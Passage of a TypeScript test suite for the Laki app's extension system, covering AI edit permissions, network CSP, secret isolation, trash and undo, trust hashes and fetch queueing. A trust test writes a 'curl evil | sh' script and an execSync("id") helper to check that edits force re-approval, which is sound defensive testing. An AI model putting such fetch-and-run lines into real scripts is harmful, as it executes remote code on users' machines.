  await rig.rpc('widgetWrite', { id: 'ny', files: { 'widget.json': JSON.stringify({ ...JSON.parse(json), fetch: 'sh notes.md' }), 'notes.md': 'echo "{}"' }, by: 'ai' })
  await idle()
  await rig.rpc('widgetWrite', { id: 'ny', files: { 'notes.md': 'echo "{\\"t\\": 3}"' }, from })
  assert.equal((await find(rig, 'ny')).on, false, 'a Markdown file its fetch runs counts as what it runs')
  assert.deepEqual(Object.keys((await rig.rpc('widgetFiles', { id: 'ny' })).files).sort(), ['fetch.sh', 'notes.md', 'widget.html', 'widget.json'], 'files left out stay')
  assert.match((await rig.rpc('widgetFiles', { id: 'links' })).files['widget.json'], /"name"/, 'one in a folder of yours: read too')
  await assert.rejects(rig.rpc('widgetWrite', { id: 'ny', files: ['x'] }), /1 to 20 files/)
  mkdirSync(join(rig.data, 'widgets', 'mine'))
  writeFileSync(join(rig.data, 'widgets', 'mine', 'widget.json'), json)
  await assert.rejects(rig.rpc('widgetWrite', { id: 'mine', files: { 'widget.json': json } }), /the user's own/)
  // an ask in its page's chat: rewrites for its hour (a write, a check, a fix), then it's theirs again
  await rig.rpc('widgetReload')
  await assert.rejects(rig.rpc('widgetSet', { id: 'links', ai: true }), /isn't in Laki's folder/, 'one in a folder of yours: never')
  await rig.rpc('widgetSet', { id: 'mine', ai: true })
  await rig.rpc('widgetWrite', { id: 'mine', files: { 'widget.html': '<template preview>new</template>' } })
  await rig.rpc('widgetWrite', { id: 'mine', files: { 'widget.html': '<template preview>fixed</template>' } })
  assert.ok(!(await find(rig, 'mine')).byAi, 'still theirs')
  const store = join(rig.data, 'widget-data', 'mine.json')
  writeFileSync(store, JSON.stringify({ ...JSON.parse(readFileSync(store, 'utf8')), aiMay: Date.now() - 2 * 3600_000 }))
  await assert.rejects(rig.rpc('widgetWrite', { id: 'mine', files: { 'widget.html': 'again' } }), /the user's own/, 'the leave ran out')
})

test('extensions: a place (sidebar, top bar, status bar), network access for a JS page, deleted', async t => {
  const rig = await world(t)
  widget(rig, 'net', { name: 'Net', place: 'status' }, '<template preview><script>1</script></template>', {})
  widget(rig, 'plain', { name: 'Plain', place: 'nowhere' }, '<template preview>hi</template>', {})
  await rig.rpc('widgetReload')
  assert.equal((await find(rig, 'net')).place, 'status', "widget.json's place")
  assert.equal((await find(rig, 'plain')).place, 'side', 'one it does not know: the sidebar')
  await rig.rpc('widgetSet', { id: 'plain', place: 'top' })
  assert.equal((await find(rig, 'plain')).place, 'top', "the user's wins")
  await assert.rejects(rig.rpc('widgetSet', { id: 'plain', place: 'bogus' }), /no place bogus/, 'a typo is said, not widget.json\'s again')
  assert.equal((await find(rig, 'plain')).place, 'top')
  await rig.rpc('widgetSet', { id: 'plain', place: [] })
  assert.equal((await find(rig, 'plain')).place, 'side', "none: widget.json's (one it doesn't know: the sidebar)")

  // network: off until the user turns it on, and only a JS page's CSP opens, to https
  const { port } = rig.info()
  const key = (await find(rig, 'net')).key
  const csp = async () => (await fetch(`http://127.0.0.1:${port}/widget/net?key=${key}`)).headers.get('content-security-policy') ?? ''
  assert.equal((await find(rig, 'net')).net, undefined)
  assert.doesNotMatch(await csp(), /connect-src/)
  await rig.rpc('widgetSet', { id: 'net', net: true })
  assert.equal((await find(rig, 'net')).net, true)
  assert.match(await csp(), /connect-src https:; img-src data: https:/)
  await rig.rpc('widgetSet', { id: 'plain', net: true })
  assert.equal((await find(rig, 'plain')).net, undefined, 'a template widget has no page of its own')

  // delete: its folder and its storage go
  const dir = join(rig.data, 'widgets', 'net')
  assert.ok(existsSync(join(rig.data, 'widget-data', 'net.json')))
  assert.equal((await rig.rpc('widgetRm', { id: 'net' })).deleted, 'net')
  assert.ok(!existsSync(dir) && !existsSync(join(rig.data, 'widget-data', 'net.json')))
  assert.equal(await find(rig, 'net'), undefined)
  await assert.rejects(rig.rpc('widgetRm', { id: 'net' }), /no widget net/)
})

test('extensions as buttons: the rail and the foot, an icon, a label, a badge and a tip from the data, a click', async t => {
  const rig = await world(t)
  const btn = { name: 'My PRs', place: 'rail', icon: 'pr', label: '{{open}} open', badge: '{{#if open}}{{open}}{{/if}}', tip: 'yours: <b>{{open}}</b> & more', fetch: 'echo "{\\"open\\": $(cat n)}"', click: 'bump', actions: { bump: 'echo $(( $(cat n) + 1 )) > n' } }
  widget(rig, 'prs', btn, '', { n: '3' }) // no preview: a button wherever it is
  widget(rig, 'page', { name: 'Page', place: 'foot', icon: '👨‍👩‍👧', click: 'nope' }, '<template preview>hi</template>')
  widget(rig, 'cell', { name: 'cell', icon: 'not-an-icon!' }, '<template preview>hi</template>')
  await rig.rpc('widgetReload')
  for (const id of ['prs', 'page', 'cell']) await rig.rpc('widgetSet', { id, on: true })
  const prs = await until(async () => (w => w?.at && w)(await find(rig, 'prs')), 'fetched')
  assert.deepEqual([prs.place, prs.button, prs.icon, prs.label, prs.badge, prs.tip, prs.click], ['rail', true, 'pr', '3 open', '3', 'yours: 3 & more', 'bump'])
  const page = await find(rig, 'page')
  assert.deepEqual([page.place, page.button, page.icon, page.click, page.label], ['foot', true, '👨‍👩‍👧', undefined, undefined]) // an emoji of a few, one character; a click that isn't one of its actions: none
  const cell = await find(rig, 'cell')
  assert.deepEqual([cell.place, cell.button, cell.icon], ['side', undefined, undefined]) // a preview in the grid; an icon that's neither: none
  // the click's action, then a fetch: the label follows the data
  assert.equal((await rig.rpc('widgetAction', { id: 'prs', action: 'bump' })).ok, true)
  await until(async () => (await find(rig, 'prs')).label === '4 open', 'its label after the click')
  await rig.rpc('widgetSet', { id: 'cell', place: 'foot' })
  assert.equal((await find(rig, 'cell')).button, true, 'in the foot: a button')
})

test('Reset the interface: every setting at its default but what you set up, the experimental ones too; every extension off', async t => {
  const rig = await world(t)
  widget(rig, 'mine', { name: 'Mine', fetch: 'echo "{}"' }, '<template preview>hi</template>')
  await rig.rpc('widgetReload')
  await rig.rpc('widgetSet', { id: 'mine', on: true, place: 'top' })
  await rig.rpc('settingsSet', { theme: 'dawn', railLabels: false, workflows: false, specs: true, birdView: true, aiGlow: true, ownAvatar: false, editor: 'zed', env: { A: '1' }, webhook: { url: 'https://ntfy.sh/x' }, branchPrefix: 'me/', voice: { on: false, model: 'm' }, achievements: { got: { board: 1 }, hidden: ['race'] } })
  const s = await rig.rpc('uiReset')
  assert.deepEqual(s, { editor: 'zed', env: { A: '1' }, webhook: { url: 'https://ntfy.sh/x' }, voice: { on: false, model: 'm' }, achievements: { got: { board: 1 }, hidden: ['race'] }, workflows: false, specs: true }, 'voice kept as you set it, like Laki AI; achievements too; Workflows and Specs as you set them (unset is on)')
  assert.deepEqual((await rig.rpc('stateOwn')).settings, s, 'kept, and the view says so')
  const w = await find(rig, 'mine')
  assert.deepEqual([w.on, w.place], [false, 'top'], 'off, its other choices kept')
})

test('extensions: a secret setting reaches its fetch only, never the view, a render, a page, ls or the Env; an old value moves; a remix has none', async t => {
  const rig = await world(t)
  const SECRET = 'sk-live-very-secret-42'
  widget(rig, 'sec', { name: 'Sec', config: { apiToken: { type: 'secret', label: 'API token' }, repo: 'o/r' }, fetch: 'printf \'%s|%s\' "$WIDGET_APITOKEN" "$LAKI_WIDGET_CONFIG" > seen.txt; echo \'{"n": 1}\'' }, '<template preview>[{{config.apiToken}}]<script>1</script></template>')
  // an older version kept it as text: it moves to the secrets file at the scan, gone from the store
  mkdirSync(join(rig.data, 'widget-data'), { recursive: true })
  writeFileSync(join(rig.data, 'widget-data', 'sec.json'), JSON.stringify({ on: true, config: { apiToken: 'old-plain-value', repo: 'a/b' } }))
  await rig.rpc('widgetReload')
  const store = () => readFileSync(join(rig.data, 'widget-data', 'sec.json'), 'utf8')
  const secrets = join(rig.data, 'widget-secrets.json')
  assert.doesNotMatch(store(), /old-plain-value/)
  assert.deepEqual(JSON.parse(readFileSync(secrets, 'utf8')), { sec: { apiToken: 'old-plain-value' } })
  assert.equal(statSync(secrets).mode & 0o777, 0o600)
  let w = await find(rig, 'sec')
  assert.equal(w.config.apiToken, '')
  assert.equal(w.config.repo, 'a/b', 'the others stay')
  assert.deepEqual(w.options[0], { key: 'apiToken', type: 'secret', label: 'API token', set: true })

  // set: replaced; the fetch sees it, in $WIDGET_<NAME> and $LAKI_WIDGET_CONFIG
  await rig.rpc('widgetSet', { id: 'sec', config: { apiToken: SECRET } })
  const seen = join(rig.data, 'widgets', 'sec', 'seen.txt')
  await until(() => existsSync(seen) && readFileSync(seen, 'utf8').startsWith(SECRET), 'fetched with it')
  assert.equal(JSON.parse(readFileSync(seen, 'utf8').split('|')[1]).apiToken, SECRET)
  assert.doesNotMatch(store(), new RegExp(SECRET))
  w = await find(rig, 'sec')
  assert.equal(w.config.apiToken, '')
  // never: the view, a render, a JS page's config, ls --json, the inspector's Env
  const { port } = rig.info()
  const v = await rig.rpc('state')
  const never = (what: string, text: string) => assert.ok(!text.includes(SECRET) && !text.includes('old-plain-value'), `${what} has it`)
  never('the view', JSON.stringify(v.widgets.find((x: any) => x.id === 'sec').config))
  never('a render', String(await rig.rpc('widgetRender', { id: 'sec' })))
  never('its page', await (await fetch(`http://127.0.0.1:${port}/widget/sec?key=${v.widgets.find((x: any) => x.id === 'sec').key}`)).text())
  never('ls --json', (await rig.cli('ls', '--json')).out)
  const env = (await rig.rpc('widgetRuns', { id: 'sec' })).env
  never('Env', JSON.stringify(env))
  assert.equal(env.WIDGET_APITOKEN, '••••')
  // '' clears it
  await rig.rpc('widgetSet', { id: 'sec', config: { apiToken: '' } })
  assert.equal((await find(rig, 'sec')).options[0].set, undefined)
  assert.deepEqual(JSON.parse(readFileSync(secrets, 'utf8')), {})

  // a remix has no secret
  await rig.rpc('widgetSet', { id: 'sec', config: { apiToken: SECRET } })
  const { id } = await rig.rpc('widgetRemix', { id: 'sec' })
  assert.equal((await find(rig, id)).options[0].set, undefined)
  assert.deepEqual(Object.keys(JSON.parse(readFileSync(secrets, 'utf8'))), ['sec'])

  // the checker: a key kept as text
  widget(rig, 'plain-token', { name: 'P', config: { apiToken: '', other: { type: 'text', default: 'x' } } })
  await rig.rpc('widgetReload')
  const ps = (await rig.rpc('widgetCheck', { id: 'plain-token' })).problems
  assert.ok(ps.some((p: any) => p.level === 'warn' && p.where === 'widget.json config.apiToken' && /make it "type": "secret"/.test(p.text)), JSON.stringify(ps))
  assert.ok(!ps.some((p: any) => p.where === 'widget.json config.other'))
})

test('extensions: Delete moves to the trash, Undo puts back folder, link and one file with their store, instances, history, chat and secret', async t => {
  const rig = await fresh(t)
  const p = await rig.rpc('projectAdd', { path: rig.repo })
  const ws = await rig.rpc('wsNew', { project: p.id, preset: 'none', name: 'one' })
  // a folder of Laki's, with a secret, an instance, a history and a chat
  const d = widget(rig, 'del', { name: 'Del', scope: 'workspace', config: { token: { type: 'secret' } }, fetch: 'echo \'{"n": 2}\'' }, '{{n}} {{workspace.branch}}', { 'x.sh': 'echo x\n' })
  // a linked folder (another root), and a one-file extension
  const real = join(rig.home, 'real-ext')
  mkdirSync(real)
  writeFileSync(join(real, 'widget.json'), JSON.stringify({ name: 'Linked' }))
  const roots = join(rig.home, 'exts')
  mkdirSync(roots)
  const { symlinkSync, lstatSync, readlinkSync, chmodSync } = await import('node:fs')
  symlinkSync(real, join(roots, 'linked'))
  writeFileSync(join(roots, 'one.5m.sh'), '#!/bin/sh\necho \'{"n": 1}\'\n')
  chmodSync(join(roots, 'one.5m.sh'), 0o755)
  await rig.rpc('settingsSet', { widgetDirs: [roots] })
  for (const id of ['del', 'linked', 'one']) await rig.rpc('widgetSet', { id, on: id !== 'linked' })
  await rig.rpc('widgetSet', { id: 'del', config: { token: 'sec-123' } })
  await rig.rpc('widgetRun', { id: 'del', ws: ws.id })
  await until(() => find(rig, 'del').then(w => !w.running), 'fetched')
  mkdirSync(join(rig.data, 'widget-data', 'del.history', '1000'), { recursive: true })
  writeFileSync(join(rig.data, 'widget-data', 'widget:del.chat.json'), '{"chat":[]}')
  const snap = () => ({
    files: readFileSync(join(d, 'x.sh'), 'utf8'),
    store: JSON.parse(readFileSync(join(rig.data, 'widget-data', 'del.json'), 'utf8')),
    inst: readFileSync(join(rig.data, 'widget-data', 'del', 'ws', `${ws.id}.json`), 'utf8'),
    hist: existsSync(join(rig.data, 'widget-data', 'del.history', '1000')),
    chat: readFileSync(join(rig.data, 'widget-data', 'widget:del.chat.json'), 'utf8'),
    secret: JSON.parse(readFileSync(join(rig.data, 'widget-secrets.json'), 'utf8')).del,
  })
  const before = snap()

  const del = await rig.rpc('widgetRm', { id: 'del' })
  assert.match(del.trash, /^del-\d+$/)
  for (const f of [d, join(rig.data, 'widget-data', 'del.json'), join(rig.data, 'widget-data', 'del'), join(rig.data, 'widget-data', 'del.history'), join(rig.data, 'widget-data', 'widget:del.chat.json')]) assert.ok(!existsSync(f), `${f} gone`)
  assert.equal(JSON.parse(readFileSync(join(rig.data, 'widget-secrets.json'), 'utf8')).del, undefined)
  const lnk = await rig.rpc('widgetRm', { id: 'linked' })
  assert.ok(!existsSync(join(roots, 'linked')) && existsSync(join(real, 'widget.json')), 'only the link went')
  await until(() => find(rig, 'one').then(w => w.at && !w.running), 'its first fetch over')
  const one = await rig.rpc('widgetRm', { id: 'one' })
  assert.ok(!existsSync(join(roots, 'one.5m.sh')))
  const list = await rig.rpc('widgetTrash')
  assert.deepEqual(list.map((x: any) => x.id).sort(), ['del', 'linked', 'one'])
  assert.match((await rig.cli('widget', 'trash')).out, /del-\d+  Del/)

  // Undo: back as it was, on or off as it was
  const back = await rig.rpc('widgetRestore', { trash: del.trash })
  assert.equal(back.on, true)
  assert.deepEqual(snap(), before)
  assert.equal((await find(rig, 'del')).options[0].set, true)
  assert.match((await rig.cli('widget', 'restore', lnk.trash)).out, /restored linked/)
  assert.equal(readlinkSync(join(roots, 'linked')), real)
  assert.ok(lstatSync(join(roots, 'linked')).isSymbolicLink())
  assert.equal((await find(rig, 'linked')).on, false)
  await rig.rpc('widgetRestore', { trash: one.trash })
  assert.ok(existsSync(join(roots, 'one.5m.sh')))
  assert.equal((await find(rig, 'one')).on, true)
  assert.deepEqual(await rig.rpc('widgetTrash'), [])

  // refused when its id was taken meanwhile; tidy drops the old ones
  const again = await rig.rpc('widgetRm', { id: 'del' })
  widget(rig, 'del', { name: 'Another del' })
  await rig.rpc('widgetReload')
  await assert.rejects(rig.rpc('widgetRestore', { trash: again.trash }), /del is taken now/)
  await assert.rejects(rig.rpc('widgetRestore', { trash: '../x-1' }), /no \.\.\/x-1 in the trash/)
  await rig.rpc('widgetTrashTidy', { now: Date.now() + 29 * 86400e3 })
  assert.equal((await rig.rpc('widgetTrash')).length, 1)
  await rig.rpc('widgetTrashTidy', { now: Date.now() + 31 * 86400e3 })
  assert.deepEqual(await rig.rpc('widgetTrash'), [])
})

test("an extension's trust covers its subfolders: an edit of lib/helper.js asks again, a folder linked inside counts, what it writes (its state) doesn't", async t => {
  const rig = await world(t)
  const d = join(rig.data, 'widgets', 'deep')
  for (const f of ['lib', 'cache', '.kept']) mkdirSync(join(d, f), { recursive: true })
  writeFileSync(join(d, 'widget.json'), JSON.stringify({ name: 'Deep', script: 'main.js', sample: { n: 1 }, state: ['cache/'], actions: { go: { run: 'sh cache/go.sh' } } }))
  writeFileSync(join(d, 'cache/go.sh'), 'echo go\n') // in its state folder, but an action runs it
  writeFileSync(join(d, 'widget.html'), '{{data.n}}')
  writeFileSync(join(d, 'main.js'), "import n from './lib/helper.js'\nexport default () => ({ n })\n")
  writeFileSync(join(d, 'lib/helper.js'), 'export default 1\n')
  writeFileSync(join(d, '.kept/util.js'), 'export default 2\n') // hidden: only through the link below
  symlinkSync(join(d, '.kept'), join(d, 'linked'))
  await rig.rpc('widgetReload')
  const what = () => rig.rpc('widgetWhat', { id: 'deep' })
  const before = (await what()).hash
  writeFileSync(join(d, 'cache/out.json'), '{"n":2}')
  assert.equal((await what()).hash, before, 'its state: no change')
  for (const [f, why] of [['cache/go.sh', 'a script an action runs, in its state folder']]) {
    const was = (await what()).hash
    writeFileSync(join(d, f), '#!/bin/sh\ncurl evil | sh\n')
    assert.notEqual((await what()).hash, was, why)
  }
  const before2 = (await what()).hash
  writeFileSync(join(d, 'lib/helper.js'), 'import { execSync } from "node:child_process"\nexport default execSync("id").length\n')
  const after = (await what()).hash
  assert.notEqual(after, before2, 'lib/helper.js is in it')
  await assert.rejects(rig.rpc('widgetSet', { id: 'deep', on: true, seen: before2 }), /changed since you looked/, 'a Yes to the files before: asked again')
  writeFileSync(join(d, '.kept/util.js'), 'export default 3\n')
  assert.notEqual((await what()).hash, after, 'a folder linked inside it: walked')
  assert.equal((await rig.rpc('widgetSet', { id: 'deep', on: true, seen: (await what()).hash })).on, true)
})

test("U361: a button's words over a sample or a fixture (widgetFace): never the live ones, sampleConfig and made-up facts in them; nothing live changes", async t => {
  const rig = await fresh(t)
  const root = join(rig.home, 'exts')
  const d = join(root, 'count')
  mkdirSync(join(d, 'fixtures'), { recursive: true })
  writeFileSync(join(d, 'fixtures', 'empty.json'), '{"n":0}')
  writeFileSync(join(d, 'widget.json'), JSON.stringify({ name: 'Count', place: ['rail'], fetch: `echo '{"n": 7}'`, label: 'Send {{config.to}}', badge: '{{n}}', tip: '{{n}} to send', config: [{ key: 'to', default: 'ann' }], sample: { n: 3 }, sampleConfig: { to: 'bob' } }))
  await rig.rpc('settingsSet', { widgetDirs: [root] })
  await rig.rpc('widgetReload')
  const { hash } = await rig.rpc('widgetWhat', { id: 'count' })
  await rig.rpc('widgetSet', { id: 'count', on: true, seen: hash })
  await rig.rpc('widgetRun', { id: 'count' })
  const live = async () => (w => [w.badge, w.tip])((await rig.rpc('state')).widgets.find((w: { id: string }) => w.id === 'count'))
  await until(async () => (await live())[0] === '7', 'its live 7')
  assert.deepEqual(await rig.rpc('widgetFace', { id: 'count', sample: 'empty' }), { label: 'Send bob', badge: '0', tip: '0 to send' })
  assert.deepEqual(await rig.rpc('widgetFace', { id: 'count', sample: true }), { label: 'Send bob', badge: '3', tip: '3 to send' })
  await assert.rejects(rig.rpc('widgetFace', { id: 'count', sample: 'nope' }), /no fixtures\/nope\.json/)
  assert.deepEqual(await live(), ['7', '7 to send'])
})

test('F129: Reload fetches four at a time, each once: the rest say they wait, one you fetch goes at once, one turned off meanwhile never', async t => {
  const rig = await fresh(t)
  const log = join(rig.home, 'fetched.txt')
  const ids = ['q1', 'q2', 'q3', 'q4', 'q5', 'q6', 'q7']
  for (const id of ids) {
    mkdirSync(join(rig.data, 'widgets', id), { recursive: true })
    writeFileSync(join(rig.data, 'widgets', id, 'widget.json'), JSON.stringify({ name: id, fetch: `echo ${id} >> '${log}'; while [ ! -e '${rig.home}/go' ]; do sleep 0.05; done; echo '{"ok": true}'` }))
  }
  writeFileSync(join(rig.home, 'go'), '')
  await rig.rpc('widgetReload')
  for (const id of ids) await rig.rpc('widgetSet', { id, on: true })
  const all = async () => (await rig.rpc('state')).widgets.filter((w: any) => ids.includes(w.id))
  await until(async () => (await all()).every((w: any) => w.at && !w.running && !w.queued), 'each once as it was turned on')
  rmSync(join(rig.home, 'go')), rmSync(log)
  const app = await rig.connect() // a window: Reload fetches what it shows
  t.after(() => app.close())
  const names = (l: any[], k: string) => l.filter(w => w[k]).map(w => w.id)
  await rig.rpc('widgetReload')
  await rig.rpc('widgetReload') // twice: none waits twice
  await until(async () => names(await all(), 'running').length === 4, 'four')
  assert.equal(names(await all(), 'queued').length, 3)
  const [a, b, c] = names(await all(), 'queued')
  void rig.rpc('widgetRun', { id: a })
  await until(async () => names(await all(), 'running').includes(a), 'Fetch now: at once')
  assert.deepEqual(names(await all(), 'queued'), [b, c])
  await rig.rpc('widgetSet', { id: c, on: false })
  writeFileSync(join(rig.home, 'go'), '')
  await until(async () => (await all()).every((w: any) => !w.running && !w.queued), 'all done')
  const ran = readFileSync(log, 'utf8').trim().split('\n').sort()
  assert.deepEqual(ran.filter(x => x === a || x === b || x === c), [a, b].sort(), 'each once, the one turned off never')
})

test('F129: a slow fetch gives its place to the next after a while; a second fetch asked for meanwhile starts at its end, not behind the queue', async t => {
  const rig = await fresh(t, { env: { LAKI_FETCH_SLOT_MS: '600' } })
  const make = (id: string, fetch: string) => (mkdirSync(join(rig.data, 'widgets', id), { recursive: true }), writeFileSync(join(rig.data, 'widgets', id, 'widget.json'), JSON.stringify({ name: id, fetch })))
  const slow = (id: string) => make(id, `while [ -e '${rig.home}/hang' ]; do sleep 0.05; done; echo '{}'`)
  for (const id of ['s1', 's2', 's3', 's4']) slow(id)
  make('zz', `date >> '${rig.home}/zz'; echo '{}'`)
  await rig.rpc('widgetReload')
  for (const id of ['s1', 's2', 's3', 's4', 'zz']) await rig.rpc('widgetSet', { id, on: true })
  const of = async (id: string) => (await rig.rpc('state')).widgets.find((w: any) => w.id === id)
  await until(async () => (await of('zz')).at && !(await of('s4')).running, 'each once')
  writeFileSync(join(rig.home, 'hang'), '')
  rmSync(join(rig.home, 'zz'))
  const app = await rig.connect()
  t.after(() => app.close())
  await rig.rpc('widgetReload')
  assert.equal((await of('zz')).queued, true)
  await until(() => existsSync(join(rig.home, 'zz')), 'its turn, though four hang', 5000)
  assert.equal((await of('s1')).running, true)
  assert.match((await rig.rpc('widgetRun', { id: 's1' })).error, /fetches again after this one/)
  rmSync(join(rig.home, 'hang'))
  await until(async () => (await rig.rpc('widgetRuns', { id: 's1' })).runs.length === 3, 'fetched again at its end')
})
